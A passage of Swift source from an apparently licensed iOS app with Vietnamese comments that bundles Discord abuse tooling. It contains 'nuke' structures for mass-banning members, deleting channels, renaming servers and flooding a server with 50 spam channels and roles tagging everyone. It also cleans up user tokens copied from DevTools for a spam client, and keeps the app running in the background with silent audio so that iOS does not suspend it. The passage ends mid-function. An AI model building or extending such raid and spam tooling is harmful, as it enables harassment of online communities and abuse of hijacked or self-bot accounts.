            blockAlert = MultiTaskBlockAlert(
                title: "Đạt Giới Hạn Song Song",
                message: "⚠️ Tối đa \(maxGroups) chức năng được phép chạy song song cùng lúc. Vui lòng dừng bớt 1 chức năng đang chạy!",
                isLicenseLocked: false,
                stopTargetGroups: Array(others),
                stopButtonTitle: "Dừng tác vụ đang chạy"
            )
            return false
        }

        return true
    }

    /// Tự động dừng các tác vụ bị thu hồi quyền khi Cloudflare cập nhật allowed_features trực tiếp
    func enforceLicenseRestrictions() {
        let lic = LicenseManager.shared
        // 1. Dừng mọi tác vụ mà scope tương ứng đã bị khóa
        for (grp, entry) in Array(entries) {
            let allowed = entry.requiredScopes.contains { lic.isFeatureUnlocked($0) }
            if !allowed {
                entries.removeValue(forKey: grp)
                entry.stopHandler()
            }
        }
        // 2. Nếu quyền multi_task bị thu hồi trong khi đang chạy > 1 tác vụ -> chỉ giữ tác vụ mở sớm nhất
        if !lic.isFeatureUnlocked(.multiTask) && entries.count > 1 {
            let ordered = entries.values.sorted { $0.startedAt < $1.startedAt }
            for extra in ordered.dropFirst() {
                entries.removeValue(forKey: extra.group)
                extra.stopHandler()
            }
            LiveUpdateManager.shared.showMaintenanceToast("🔒 Quyền Chạy Song Song đã bị thu hồi — chỉ giữ 1 chức năng đang chạy.")
        }
        syncPublishedTasks()
    }
}

struct BotInfo: Codable { let id, username: String; let discriminator, avatar: String?; let bot: Bool? }
struct BotConfig: Codable {
    var token, username, userId: String
    var avatarHash, discriminator: String?
    var displayName: String {
        if let d = discriminator, d != "0" { return "\(username)#\(d)" }
        return username
    }
    var avatarURL: URL? {
        guard let h = avatarHash, !AppEndpoints.cdnAvatars.isEmpty else { return nil }
        return URL(string: "\(AppEndpoints.cdnAvatars)/\(userId)/\(h).png?size=128")
    }
}

struct GuildRole: Codable { let id, name: String; let position: Int }
struct BotMember: Codable { let user: BotMemberUser?; let roles: [String]? }
struct BotMemberUser: Codable { let id: String; let username: String?; let bot: Bool? }

struct NukeGuild: Codable {
    let id, name: String
    let icon: String?
    let permissions: String
    let owner: Bool?
    var bits: UInt64 { UInt64(permissions) ?? 0 }
    var isOwner: Bool { owner ?? false }
    var isAdmin: Bool { bits & (1 << 3) != 0 }
    var canManageGuild: Bool { bits & (1 << 5) != 0 }
    var canManageChannels: Bool { bits & (1 << 4) != 0 }
    var canBan: Bool { bits & (1 << 2) != 0 }
    var canManageRoles: Bool { bits & (1 << 28) != 0 }
    var canMassBan: Bool { isOwner || isAdmin || canBan }
    var canDeleteChannels: Bool { isOwner || isAdmin || canManageChannels }
    var canCreateChannels: Bool { isOwner || isAdmin || canManageChannels }
    var canCreateRoles: Bool { isOwner || isAdmin || canManageRoles }
    var canRenameGuild: Bool { isOwner || isAdmin || canManageGuild }
    var canDoAnything: Bool {
        canMassBan || canDeleteChannels || canCreateChannels || canCreateRoles || canRenameGuild
    }
}

struct GuildPermissions {
    var massBan = false, deleteChannels = false, createChannels = false
    var createRoles = false, renameGuild = false
    var any: Bool { massBan || deleteChannels || createChannels || createRoles || renameGuild }
}

enum NukeStepType: String, CaseIterable, Identifiable {
    case massBan = "Mass Ban"
    case deleteChannels = "Xóa kênh"
    case renameGuild = "Đổi tên server"
    case createRoles = "Tạo Role"
    case createChannels = "Tạo kênh + Spam"
    var id: String { rawValue }
    var icon: String {
        switch self {
        case .massBan: return "hammer.fill"
        case .deleteChannels: return "trash.fill"
        case .renameGuild: return "pencil"
        case .createRoles: return "star.fill"
        case .createChannels: return "plus.rectangle.on.rectangle"
        }
    }
}

struct NukeConfig {
    var enabledSteps: Set<NukeStepType> = [.createChannels]
    var stepOrder: [NukeStepType] = NukeStepType.allCases
    var banDelay: Double = 0.02
    var deleteDelay: Double = 0.05
    var createChDelay: Double = 0.10
    var createRoleDelay: Double = 0.10
    var msgDelay: Double = 0.10
    var banRoleId = ""
    var roleName = ""
    var roleCount = 50
    var channelName = "nuked-by-tool"
    var channelCount = 50
    var messageContent = ""
    var tagEveryone = true
    var newGuildName = ""
}

// ==========================================
// MARK: - NOW PLAYING HELPER (MULTI-FEATURE iPHONE LOCK SCREEN / CONTROL CENTER / DYNAMIC ISLAND)
// ==========================================
@MainActor
final class NowPlayingHelper: ObservableObject {
    static let shared = NowPlayingHelper()

    @Published private(set) var currentSession: NowPlayingSessionState? = nil
    @Published private(set) var activeCount: Int = 0
    @Published private(set) var activeIndex: Int = 0
    @Published var claimExclusiveNowPlaying: Bool {
        didSet {
            UserDefaults.standard.set(claimExclusiveNowPlaying, forKey: "QT_ExclusiveNowPlaying")
            if BackgroundManager.shared.isKeepAliveActive {
                BackgroundManager.shared.reconfigureAudioSession()
            }
        }
    }

    private var sessions: [NowPlayingFeature: NowPlayingSessionState] = [:]
    private var focusedFeature: NowPlayingFeature? = nil
    private var commandsInstalled = false

    private init() {
        let ud = UserDefaults.standard
        if ud.object(forKey: "QT_ExclusiveNowPlaying") == nil {
            self.claimExclusiveNowPlaying = true
        } else {
            self.claimExclusiveNowPlaying = ud.bool(forKey: "QT_ExclusiveNowPlaying")
        }
    }

    private var orderedFeatures: [NowPlayingFeature] {
        sessions.keys.sorted { lhs, rhs in
            if lhs.priority != rhs.priority { return lhs.priority > rhs.priority }
            return lhs.rawValue < rhs.rawValue
        }
    }

    private func installRemoteCommandsIfNeeded() {
        guard !commandsInstalled else { return }
        commandsInstalled = true
        let cc = MPRemoteCommandCenter.shared()

        cc.playCommand.removeTarget(nil)
        cc.pauseCommand.removeTarget(nil)
        cc.togglePlayPauseCommand.removeTarget(nil)
        cc.stopCommand.removeTarget(nil)
        cc.nextTrackCommand.removeTarget(nil)
        cc.previousTrackCommand.removeTarget(nil)
        cc.changePlaybackPositionCommand.removeTarget(nil)

        cc.playCommand.addTarget { [weak self] _ in
            Task { @MainActor in self?.triggerPlay() }
            return .success
        }
        cc.pauseCommand.addTarget { [weak self] _ in
            Task { @MainActor in self?.triggerPause() }
            return .success
        }
        cc.togglePlayPauseCommand.addTarget { [weak self] _ in
            Task { @MainActor in self?.triggerPlayPause() }
            return .success
        }
        cc.stopCommand.addTarget { [weak self] _ in
            Task { @MainActor in self?.triggerStopCurrent() }
            return .success
        }
        cc.nextTrackCommand.addTarget { [weak self] _ in
            Task { @MainActor in self?.triggerNext() }
            return .success
        }
        cc.previousTrackCommand.addTarget { [weak self] _ in
            Task { @MainActor in self?.triggerPrevious() }
            return .success
        }
        cc.changePlaybackPositionCommand.addTarget { [weak self] event in
            guard let posEvent = event as? MPChangePlaybackPositionCommandEvent else {
                return .commandFailed
            }
            let pos = posEvent.positionTime
            Task { @MainActor in self?.triggerSeek(to: pos) }
            return .success
        }
    }

    // MARK: Multi-Feature Session Registry

    func registerSession(_ state: NowPlayingSessionState, focus: Bool = true) {
        installRemoteCommandsIfNeeded()
        UIApplication.shared.beginReceivingRemoteControlEvents()
        sessions[state.feature] = state
        if focus || focusedFeature == nil || sessions[focusedFeature!] == nil {
            focusedFeature = state.feature
        }
        refreshPublishedAndSystem()
    }

    func updateSession(
        _ feature: NowPlayingFeature,
        title: String? = nil,
        detail: String? = nil,
        controlsHint: String? = nil,
        isPaused: Bool? = nil,
        elapsedTime: Double? = nil,
        duration: Double? = nil,
        isLiveStream: Bool? = nil
    ) {
        guard var s = sessions[feature] else { return }
        if let t = title { s.title = t }
        if let d = detail { s.detail = d }
        if let h = controlsHint { s.controlsHint = h }
        if let p = isPaused { s.isPaused = p }
        if let e = elapsedTime { s.elapsedTime = e }
        if let dur = duration { s.duration = dur }
        if let live = isLiveStream { s.isLiveStream = live }
        sessions[feature] = s
        if focusedFeature == feature {
            refreshPublishedAndSystem()
        }
    }

    func endSession(_ feature: NowPlayingFeature) {
        sessions.removeValue(forKey: feature)
        if focusedFeature == feature {
            focusedFeature = orderedFeatures.first
        }
        if sessions.isEmpty {
            clearSystemNowPlaying()
        } else {
            refreshPublishedAndSystem()
        }
    }

    func cycleNextSession() {
        let list = orderedFeatures
        guard list.count > 1 else { return }
        if let cur = focusedFeature, let idx = list.firstIndex(of: cur) {
            focusedFeature = list[(idx + 1) % list.count]
        } else {
            focusedFeature = list.first
        }
        refreshPublishedAndSystem()
    }

    func cyclePreviousSession() {
        let list = orderedFeatures
        guard list.count > 1 else { return }
        if let cur = focusedFeature, let idx = list.firstIndex(of: cur) {
            focusedFeature = list[(idx - 1 + list.count) % list.count]
        } else {
            focusedFeature = list.first
        }
        refreshPublishedAndSystem()
    }

    func focusSession(_ feature: NowPlayingFeature) {
        guard sessions[feature] != nil else { return }
        focusedFeature = feature
        refreshPublishedAndSystem()
    }

    func refreshNowPlaying() {
        guard !sessions.isEmpty else { return }
        refreshPublishedAndSystem()
    }

    func startPreviewSession() {
        BackgroundManager.shared.start(tag: "preview")
        let brand = RemoteUIBundleVault.shared.previewBrandTitle
        let prefix = brand.isEmpty ? "Studio" : brand
        registerSession(
            NowPlayingSessionState(
                feature: .preview,
                title: "\(prefix) • Đã kết nối",
                detail: "Widget màn hình khóa iPhone hoạt động 100%",
                controlsHint: "⏸ Tạm dừng • ◀◀/▶▶ Tương tác • Nhấn ■ để tắt",
                isPaused: false,
                elapsedTime: 0,
                duration: 0,
                isLiveStream: true,
                onPlay: { [weak self] in
                    self?.updateSession(.preview, title: "\(prefix) • Đang chạy", isPaused: false)
                },
                onPause: { [weak self] in
                    self?.updateSession(.preview, title: "\(prefix) • Tạm dừng", isPaused: true)
                },
                onStop: { [weak self] in
                    self?.stopPreviewSession()
                }
            ),
            focus: true
        )
    }

    func stopPreviewSession() {
        endSession(.preview)
        BackgroundManager.shared.stop(tag: "preview")
    }

    // MARK: Remote & Floating Bar Actions

    func triggerPlay() {
        guard let active = currentSession else { return }
        if let play = active.onPlay {
            play()
        } else if !active.isPaused {
            refreshPublishedAndSystem()
        }
    }

    func triggerPause() {
        guard let active = currentSession else { return }
        if let pause = active.onPause {
            pause()
        } else if let stop = active.onStop {
            stop()
        }
    }

    func triggerPlayPause() {
        guard let active = currentSession else { return }
        if active.isPaused {
            triggerPlay()
        } else {
            triggerPause()
        }
    }

    func triggerStopCurrent() {
        guard let active = currentSession else { return }
        if let stop = active.onStop {
            stop()
        } else {
            endSession(active.feature)
        }
    }

    func triggerNext() {
        guard let active = currentSession else { return }
        if let next = active.onNext {
            next()
        } else if orderedFeatures.count > 1 {
            cycleNextSession()
        }
    }

    func triggerPrevious() {
        guard let active = currentSession else { return }
        if let prev = active.onPrevious {
            prev()
        } else if orderedFeatures.count > 1 {
            cyclePreviousSession()
        }
    }

    func triggerSeek(to seconds: Double) {
        guard let active = currentSession else { return }
        active.onSeek?(seconds)
    }

    // MARK: Legacy Compatibility Helpers

    func start(onStop: (@MainActor () -> Void)? = nil) {
        let brand = RemoteUIBundleVault.shared.previewBrandTitle
        let title = brand.isEmpty ? "Studio" : brand
        registerSession(
            NowPlayingSessionState(
                feature: .preview,
                title: title,
                detail: "Đang hoạt động nền 24/7",
                controlsHint: title,
                onStop: onStop
            ),
            focus: false
        )
    }

    func update(title: String, detail: String) {
        if let f = focusedFeature {
            updateSession(f, title: title, detail: detail)
        }
    }

    func stop() {
        sessions.removeAll()
        focusedFeature = nil
        clearSystemNowPlaying()
    }

    // MARK: System Sync (MPNowPlayingInfoCenter + MPRemoteCommandCenter)

    private func refreshPublishedAndSystem() {
        let list = orderedFeatures
        if focusedFeature == nil || sessions[focusedFeature!] == nil {
            focusedFeature = list.first
        }
        activeCount = list.count
        if let f = focusedFeature, let idx = list.firstIndex(of: f), let state = sessions[f] {
            activeIndex = idx
            currentSession = state
            pushToSystem(state: state, index: idx, total: list.count)
        } else {
            activeIndex = 0
            currentSession = nil
            clearSystemNowPlaying()
        }
    }

    private func pushToSystem(state: NowPlayingSessionState, index: Int, total: Int) {
        let cc = MPRemoteCommandCenter.shared()
        let hasPlayPause = state.supportsPauseResume || state.onStop != nil
        cc.playCommand.isEnabled = state.onPlay != nil || state.isPaused
        cc.pauseCommand.isEnabled = hasPlayPause
        cc.togglePlayPauseCommand.isEnabled = hasPlayPause
        cc.stopCommand.isEnabled = state.onStop != nil
        cc.nextTrackCommand.isEnabled = state.onNext != nil || total > 1
        cc.previousTrackCommand.isEnabled = state.onPrevious != nil || total > 1
        cc.changePlaybackPositionCommand.isEnabled = state.onSeek != nil && state.duration > 0

        let albumPrefix = total > 1 ? "[\(index + 1)/\(total)] " : ""
        let albumText = "\(albumPrefix)\(state.controlsHint)"

        var info: [String: Any] = [:]
        info[MPMediaItemPropertyTitle] = state.title
        info[MPMediaItemPropertyArtist] = state.detail
        info[MPMediaItemPropertyAlbumTitle] = albumText
        info[MPMediaItemPropertyArtwork] = NowPlayingArtworkFactory.artwork(for: state.feature)
        info[MPNowPlayingInfoPropertyIsLiveStream] = state.isLiveStream
        info[MPNowPlayingInfoPropertyPlaybackRate] = state.isPaused ? 0.0 : 1.0
        info[MPNowPlayingInfoPropertyDefaultPlaybackRate] = 1.0
        info[MPNowPlayingInfoPropertyMediaType] = MPNowPlayingInfoMediaType.audio.rawValue

        if state.duration > 0 {
            info[MPMediaItemPropertyPlaybackDuration] = state.duration
            info[MPNowPlayingInfoPropertyElapsedPlaybackTime] = min(max(0, state.elapsedTime), state.duration)
        } else {
            info[MPMediaItemPropertyPlaybackDuration] = 0
            info[MPNowPlayingInfoPropertyElapsedPlaybackTime] = max(0, state.elapsedTime)
        }

        let center = MPNowPlayingInfoCenter.default()
        center.nowPlayingInfo = info
        if #available(iOS 16.0, *) {
            center.playbackState = state.isPaused ? .paused : .playing
        }
    }

    private func clearSystemNowPlaying() {
        currentSession = nil
        activeCount = 0
        activeIndex = 0
        let cc = MPRemoteCommandCenter.shared()
        cc.playCommand.isEnabled = false
        cc.pauseCommand.isEnabled = false
        cc.togglePlayPauseCommand.isEnabled = false
        cc.stopCommand.isEnabled = false
        cc.nextTrackCommand.isEnabled = false
        cc.previousTrackCommand.isEnabled = false
        cc.changePlaybackPositionCommand.isEnabled = false

        let center = MPNowPlayingInfoCenter.default()
        center.nowPlayingInfo = nil
        if #available(iOS 16.0, *) {
            center.playbackState = .stopped
        }
        UIApplication.shared.endReceivingRemoteControlEvents()
    }
}

// ==========================================
// MARK: - BACKGROUND 24/7 ENGINE (AVAudioPlayer Silent WAV + AVAudioEngine + Auto-Recovery)
// ==========================================
final class BackgroundManager {
    static let shared = BackgroundManager()

    private let lock = NSLock()
    private var activeTags: Set<String> = []
    private var sessionGeneration: UInt64 = 0
    private var silentPlayer: AVAudioPlayer?
    private var engine: AVAudioEngine?
    private var sourceNode: AVAudioSourceNode?
    private var bgTask: UIBackgroundTaskIdentifier = .invalid
    private var watchdogTimer: Timer?
    private var observersInstalled = false

    private init() {
        installObservers()
    }

    var isKeepAliveActive: Bool {
        lock.lock()
        let active = !activeTags.isEmpty
        lock.unlock()
        return active
    }

    private func currentGeneration() -> UInt64 {
        lock.lock()
        let g = sessionGeneration
        lock.unlock()
        return g
    }

    /// Tạo buffer WAV PCM 16-bit im lặng dài 1 giây (48kHz Mono — trùng tần số chuẩn Discord & Mic iPhone)
    private static func makeSilentWavData() -> Data {
        let sampleRate: UInt32 = 48000
        let numChannels: UInt16 = 1
        let bitsPerSample: UInt16 = 16
        let numSamples = Int(sampleRate)
        let dataSize = UInt32(numSamples * Int(numChannels) * Int(bitsPerSample / 8))
        let chunkSize = 36 + dataSize

        var d = Data(capacity: 44 + Int(dataSize))
        func appendLE16(_ v: UInt16) {
            d.append(UInt8(v & 0xFF))
            d.append(UInt8((v >> 8) & 0xFF))
        }
        func appendLE32(_ v: UInt32) {
            d.append(UInt8(v & 0xFF))
            d.append(UInt8((v >> 8) & 0xFF))
            d.append(UInt8((v >> 16) & 0xFF))
            d.append(UInt8((v >> 24) & 0xFF))
        }

        d.append(contentsOf: [0x52, 0x49, 0x46, 0x46]) // RIFF
        appendLE32(chunkSize)
        d.append(contentsOf: [0x57, 0x41, 0x56, 0x45]) // WAVE
        d.append(contentsOf: [0x66, 0x6D, 0x74, 0x20]) // fmt
        appendLE32(16)
        appendLE16(1) // PCM
        appendLE16(numChannels)
        appendLE32(sampleRate)
        appendLE32(sampleRate * UInt32(numChannels) * UInt32(bitsPerSample / 8))
        appendLE16(numChannels * (bitsPerSample / 8))
        appendLE16(bitsPerSample)
        d.append(contentsOf: [0x64, 0x61, 0x74, 0x61]) // data
        appendLE32(dataSize)
        d.append(Data(count: Int(dataSize)))
        return d
    }

    private func installObservers() {
        guard !observersInstalled else { return }
        observersInstalled = true
        let nc = NotificationCenter.default

        nc.addObserver(forName: AVAudioSession.interruptionNotification, object: nil, queue: .main) { [weak self] note in
            guard let self = self else { return }
            let typeVal = note.userInfo?[AVAudioSessionInterruptionTypeKey] as? UInt
            let type = typeVal.flatMap { AVAudioSession.InterruptionType(rawValue: $0) }
            if type == .ended {
                if self.isKeepAliveActive {
                    self.ensureRunning(forceActivate: true)
                }
                if LiveMicCaptureEngine.shared.isActivelyUsingMicrophone {
                    LiveMicCaptureEngine.shared.handleAudioRouteOrConfigChange()
                }
            } else if self.isKeepAliveActive && !LiveMicCaptureEngine.shared.isActivelyUsingMicrophone {
                DispatchQueue.main.asyncAfter(deadline: .now() + 0.6) { [weak self] in
                    guard let self = self, self.isKeepAliveActive, !LiveMicCaptureEngine.shared.isActivelyUsingMicrophone else { return }
                    self.ensureRunning()
                }
            }
        }

        nc.addObserver(forName: AVAudioSession.routeChangeNotification, object: nil, queue: .main) { [weak self] note in
            guard let self = self else { return }
            let reasonVal = note.userInfo?[AVAudioSessionRouteChangeReasonKey] as? UInt
            let reason = reasonVal.flatMap { AVAudioSession.RouteChangeReason(rawValue: $0) }
            let micActive = LiveMicCaptureEngine.shared.isActivelyUsingMicrophone
            if micActive {
                // Tránh vòng lặp vô hạn khi chính app vừa đổi category sang .playAndRecord!
                if reason == .categoryChange { return }
                LiveMicCaptureEngine.shared.handleAudioRouteOrConfigChange()
                if self.isKeepAliveActive, let p = self.silentPlayer, !p.isPlaying {
                    p.play()
                }
                return
            }
            guard self.isKeepAliveActive else { return }
            self.ensureRunning()
        }

        nc.addObserver(forName: AVAudioSession.mediaServicesWereResetNotification, object: nil, queue: .main) { [weak self] _ in
            guard let self = self else { return }
            if self.isKeepAliveActive {
                self.rebuildAudioPipeline()
            }
            if LiveMicCaptureEngine.shared.isActivelyUsingMicrophone {
                LiveMicCaptureEngine.shared.handleAudioRouteOrConfigChange()
            }
        }

        nc.addObserver(forName: UIApplication.didEnterBackgroundNotification, object: nil, queue: .main) { [weak self] _ in
            guard let self = self, self.isKeepAliveActive else { return }
            self.beginTransientBgTask()
            self.ensureRunning()
        }

        nc.addObserver(forName: UIApplication.willEnterForegroundNotification, object: nil, queue: .main) { [weak self] _ in
            guard let self = self, self.isKeepAliveActive else { return }
            self.endTransientBgTask()
            self.ensureRunning()
        }
    }

    /// Xin background task ngắn hạn để chuyển trạng thái mượt — KHÔNG gọi stop() khi hết 30s!
    private func beginTransientBgTask() {
        DispatchQueue.main.async {
            if self.bgTask != .invalid {
                UIApplication.shared.endBackgroundTask(self.bgTask)
                self.bgTask = .invalid
            }
            self.bgTask = UIApplication.shared.beginBackgroundTask(withName: "DiscordStreamKeepAlive") { [weak self] in
                guard let self = self else { return }
                if self.bgTask != .invalid {
                    UIApplication.shared.endBackgroundTask(self.bgTask)
                    self.bgTask = .invalid
                }
                if self.isKeepAliveActive {
                    self.ensureRunning()
                }
            }
        }
    }

    private func endTransientBgTask() {
        DispatchQueue.main.async {
            if self.bgTask != .invalid {
                UIApplication.shared.endBackgroundTask(self.bgTask)
                self.bgTask = .invalid
            }
        }
    }

    func audioSessionOptions() -> AVAudioSession.CategoryOptions {
        let exclusive = UserDefaults.standard.object(forKey: "QT_ExclusiveNowPlaying") == nil
            ? true
            : UserDefaults.standard.bool(forKey: "QT_ExclusiveNowPlaying")
        if exclusive {
            // Không dùng .mixWithOthers để iOS luôn cấp quyền hiển thị Widget Phát Nhạc trên Màn hình khóa & Dynamic Island
            return [.allowAirPlay, .allowBluetoothA2DP]
        }
        return [.mixWithOthers, .allowAirPlay, .allowBluetoothA2DP]
    }

    /// Dừng AVAudioEngine phụ giữ nền trước khi LiveMicCaptureEngine khởi động để 2 engine không bao giờ đụng nhau!
    func pauseSecondaryEngineForMicrophone() {
        let work = {
            if let eng = self.engine {
                eng.stop()
                eng.reset()
            }
            self.engine = nil
            self.sourceNode = nil
        }
        if Thread.isMainThread {
            work()
        } else {
            DispatchQueue.main.sync(execute: work)
        }
    }

    func applyAudioSessionCategory(forceActivate: Bool = false) {
        let session = AVAudioSession.sharedInstance()
        if LiveMicCaptureEngine.shared.isActivatingNow {
            // LiveMicCaptureEngine đang trực tiếp thiết lập .playAndRecord -> không đụng vào AVAudioSession!
            return
        }
        if LiveMicCaptureEngine.shared.isActivelyUsingMicrophone {
            // Nếu session đã là .playAndRecord, KHÔNG gọi lại setCategory vì sẽ kích hoạt AVAudioEngineConfigurationChange làm dừng thu Mic!
            if session.category != .playAndRecord {
                do {
                    try session.setCategory(
                        .playAndRecord,
                        mode: .default,
                        options: [.defaultToSpeaker, .allowBluetooth, .mixWithOthers]
                    )
                } catch {
                    do {
                        try session.setCategory(.playAndRecord, mode: .default, options: [.allowBluetooth, .mixWithOthers])
                    } catch {
                        try? session.setCategory(.playAndRecord, mode: .default, options: [.defaultToSpeaker])
                    }
                }
                try? session.setPreferredSampleRate(48000.0)
                try? session.setPreferredIOBufferDuration(0.01)
                try? session.setActive(true, options: [])
                if session.isInputGainSettable {
                    try? session.setInputGain(1.0)
                }
            } else if forceActivate {
                try? session.setActive(true, options: [])
            }
        } else {
            do {
                try session.setCategory(.playback, mode: .default, options: audioSessionOptions())
                try? session.setPreferredSampleRate(48000.0)
                try session.setActive(true, options: [])
            } catch {
                // Dự phòng bắt buộc khi chạy ngầm gặp lỗi CannotInterruptOthers (560557684): chuyển sang mixWithOthers ngay để iOS KHÔNG BAO GIỜ đóng băng tiến trình!
                try? session.setCategory(.playback, mode: .default, options: [.mixWithOthers, .allowAirPlay, .allowBluetoothA2DP])
                try? session.setPreferredSampleRate(48000.0)
                try? session.setActive(true, options: [])
            }
        }
    }

    func reconfigureAudioSession() {
        DispatchQueue.main.async {
            self.applyAudioSessionCategory(forceActivate: true)
            if self.isKeepAliveActive {
                self.silentPlayer?.play()
                if !LiveMicCaptureEngine.shared.isActivelyUsingMicrophone,
                   let eng = self.engine, !eng.isRunning {
                    try? eng.start()
                }
                Task { @MainActor in
                    NowPlayingHelper.shared.refreshNowPlaying()
                }
            }
        }
    }

    func start(tag: String = "default") {
        lock.lock()
        activeTags.insert(tag)
        sessionGeneration &+= 1
        lock.unlock()
        ensureRunning()
        startWatchdog()
    }

    func ensureRunning(forceActivate: Bool = false) {
        let work = {
            guard self.isKeepAliveActive else { return }

            let micActive = LiveMicCaptureEngine.shared.isActivelyUsingMicrophone
            self.applyAudioSessionCategory(forceActivate: forceActivate)

            if self.silentPlayer == nil {
                if let player = try? AVAudioPlayer(data: BackgroundManager.makeSilentWavData()) {
                    player.numberOfLoops = -1
                    player.volume = 0.001
                    player.prepareToPlay()
                    self.silentPlayer = player
                }
            }
            if let player = self.silentPlayer, !player.isPlaying {
                player.play()
            }

            if micActive {
                // Khi LiveMicCaptureEngine đang mở Mic 48kHz, chỉ giữ silentPlayer — KHÔNG chạy AVAudioEngine thứ 2 gây xung đột phần cứng!
                if let eng = self.engine {
                    eng.stop()
                    eng.reset()
                    self.engine = nil
                    self.sourceNode = nil
                }
                return
            }

            if self.engine == nil {
                let eng = AVAudioEngine()
                let format = AVAudioFormat(standardFormatWithSampleRate: 48000, channels: 1)!
                let node = AVAudioSourceNode { _, _, frameCount, audioBufferList -> OSStatus in
                    let abl = UnsafeMutableAudioBufferListPointer(audioBufferList)
                    for buf in abl {
                        if let ptr = buf.mData?.assumingMemoryBound(to: Float.self) {
                            memset(ptr, 0, Int(frameCount) * MemoryLayout<Float>.size)
                        }
                    }
                    return noErr
                }
                eng.attach(node)
                eng.connect(node, to: eng.mainMixerNode, format: format)
                eng.mainMixerNode.outputVolume = 0.001
                self.engine = eng
                self.sourceNode = node
            }
            if let eng = self.engine, !eng.isRunning {
                try? eng.start()
            }
        }
        if Thread.isMainThread {
            work()
        } else {
            DispatchQueue.main.async(execute: work)
        }
    }

    private func rebuildAudioPipeline() {
        silentPlayer?.stop()
        silentPlayer = nil
        engine?.stop()
        engine = nil
        sourceNode = nil
        ensureRunning(forceActivate: true)
    }

    private func startWatchdog() {
        let work = {
            if self.watchdogTimer != nil { return }
            self.watchdogTimer = Timer.scheduledTimer(withTimeInterval: 5.0, repeats: true) { [weak self] _ in
                guard let self = self else { return }
                if self.isKeepAliveActive {
                    let micActive = LiveMicCaptureEngine.shared.isActivelyUsingMicrophone
                    let playerAlive = self.silentPlayer?.isPlaying == true
                    if micActive {
                        if !playerAlive {
                            self.ensureRunning()
                        }
                        LiveMicCaptureEngine.shared.ensureRunningIfNeeded()
                    } else {
                        let engineAlive = self.engine?.isRunning == true
                        if !playerAlive || !engineAlive {
                            self.ensureRunning()
                        }
                    }
                } else {
                    self.watchdogTimer?.invalidate()
                    self.watchdogTimer = nil
                }
            }
        }
        if Thread.isMainThread {
            work()
        } else {
            DispatchQueue.main.async(execute: work)
        }
    }

    func stop(tag: String = "default") {
        lock.lock()
        let removed = activeTags.remove(tag) != nil
        let shouldShutdown = removed && activeTags.isEmpty
        lock.unlock()
        if shouldShutdown {
            stopAll()
        }
    }

    /// Giải phóng dứt điểm phần cứng Microphone (tắt chấm cam iOS ngay lập tức) rồi đồng bộ lại phiên nền nếu cần
    func releaseMicrophoneAndSyncSession() {
        let work = {
            guard !LiveMicCaptureEngine.shared.isActivelyUsingMicrophone else { return }
            // Dừng tạm engine nền cũ đang giữ route .playAndRecord để CoreAudio nhả hẳn kênh Input Mic!
            self.silentPlayer?.stop()
            self.silentPlayer = nil
            if let eng = self.engine {
                eng.stop()
                eng.reset()
            }
            self.engine = nil
            self.sourceNode = nil

            let session = AVAudioSession.sharedInstance()
            if self.isKeepAliveActive {
                try? session.setActive(false, options: [.notifyOthersOnDeactivation])
                try? session.setCategory(.playback, mode: .default, options: self.audioSessionOptions())
                self.ensureRunning(forceActivate: true)
            } else {
                try? session.setCategory(.ambient, mode: .default, options: [.mixWithOthers])
                try? session.setActive(false, options: [.notifyOthersOnDeactivation])
            }
        }
        if Thread.isMainThread {
            work()
        } else {
            DispatchQueue.main.async(execute: work)
        }
    }

    func stopAll() {
        lock.lock()
        activeTags.removeAll()
        sessionGeneration &+= 1
        let gen = sessionGeneration
        lock.unlock()
        let work = {
            // Ngăn block async cũ từ stopSpam()/stopTreo() dọn nhầm phiên vừa start() mới!
            guard !self.isKeepAliveActive, gen == self.currentGeneration() else { return }
            self.watchdogTimer?.invalidate()
            self.watchdogTimer = nil
            self.silentPlayer?.stop()
            self.silentPlayer = nil
            if let eng = self.engine {
                eng.stop()
                eng.reset()
            }
            self.engine = nil
            self.sourceNode = nil
            if LiveMicCaptureEngine.shared.isActivelyUsingMicrophone {
                LiveMicCaptureEngine.shared.stopCapture(restorePlaybackSession: false)
            }
            let session = AVAudioSession.sharedInstance()
            try? session.setCategory(.ambient, mode: .default, options: [.mixWithOthers])
            try? session.setActive(false, options: [.notifyOthersOnDeactivation])
            if self.bgTask != .invalid {
                UIApplication.shared.endBackgroundTask(self.bgTask)
                self.bgTask = .invalid
            }
        }
        if Thread.isMainThread {
            work()
        } else {
            DispatchQueue.main.async(execute: work)
        }
    }
}

// ==========================================
// MARK: - DISCORD CLIENT (SPAM)
// ==========================================
/// Làm sạch chuỗi Token Discord khi người dùng copy từ DevTools / Clipboard / File (loại bỏ dấu ngoặc kép, tiền tố Authorization/Bearer, ký tự ẩn zero-width)
func sanitizeDiscordToken(_ raw: String) -> String {
    var s = raw
        .replacingOccurrences(of: "\u{FEFF}", with: "")
        .replacingOccurrences(of: "\u{200B}", with: "")
        .replacingOccurrences(of: "\u{200C}", with: "")
        .replacingOccurrences(of: "\u{200D}", with: "")
        .replacingOccurrences(of: "\u{2060}", with: "")
        .replacingOccurrences(of: "\u{00A0}", with: " ")
        .replacingOccurrences(of: "\u{201C}", with: "\"")
        .replacingOccurrences(of: "\u{201D}", with: "\"")
        .replacingOccurrences(of: "\u{2018}", with: "'")
        .replacingOccurrences(of: "\u{2019}", with: "'")
        .replacingOccurrences(of: "\u{2014}", with: "--")
        .trimmingCharacters(in: .whitespacesAndNewlines)
    while (s.hasPrefix("\"") && s.hasSuffix("\"")) || (s.hasPrefix("'") && s.hasSuffix("'")) {
        s = String(s.dropFirst().dropLast()).trimmingCharacters(in: .whitespacesAndNewlines)
    }
    let lower = s.lowercased()
    if lower.hasPrefix("authorization:") {
        s = String(s.dropFirst("authorization:".count)).trimmingCharacters(in: .whitespacesAndNewlines)
    }
    if s.lowercased().hasPrefix("bearer ") {
        s = String(s.dropFirst("bearer ".count)).trimmingCharacters(in: .whitespacesAndNewlines)
    }
    while (s.hasPrefix("\"") && s.hasSuffix("\"")) || (s.hasPrefix("'") && s.hasSuffix("'")) {
        s = String(s.dropFirst().dropLast()).trimmingCharacters(in: .whitespacesAndNewlines)
    }
    return s.trimmingCharacters(in: .whitespacesAndNewlines)
}

/// Chỉ kết luận Token thực sự chết (DIE) khi Discord trả JSON HTTP 401 hoặc JSON mã khóa tài khoản (40002 / 20011), tránh báo DIE oan khi nghẽn mạng / 429 / trang HTML Cloudflare 5xx
func isDefinitiveDiscordTokenDeath(_ error: Error) -> Bool {
    let nsErr = error as NSError
    guard nsErr.domain == "Remote" || nsErr.domain == "UN" else { return false }
    let body = nsErr.localizedDescription.trimmingCharacters(in: .whitespacesAndNewlines).lowercased()
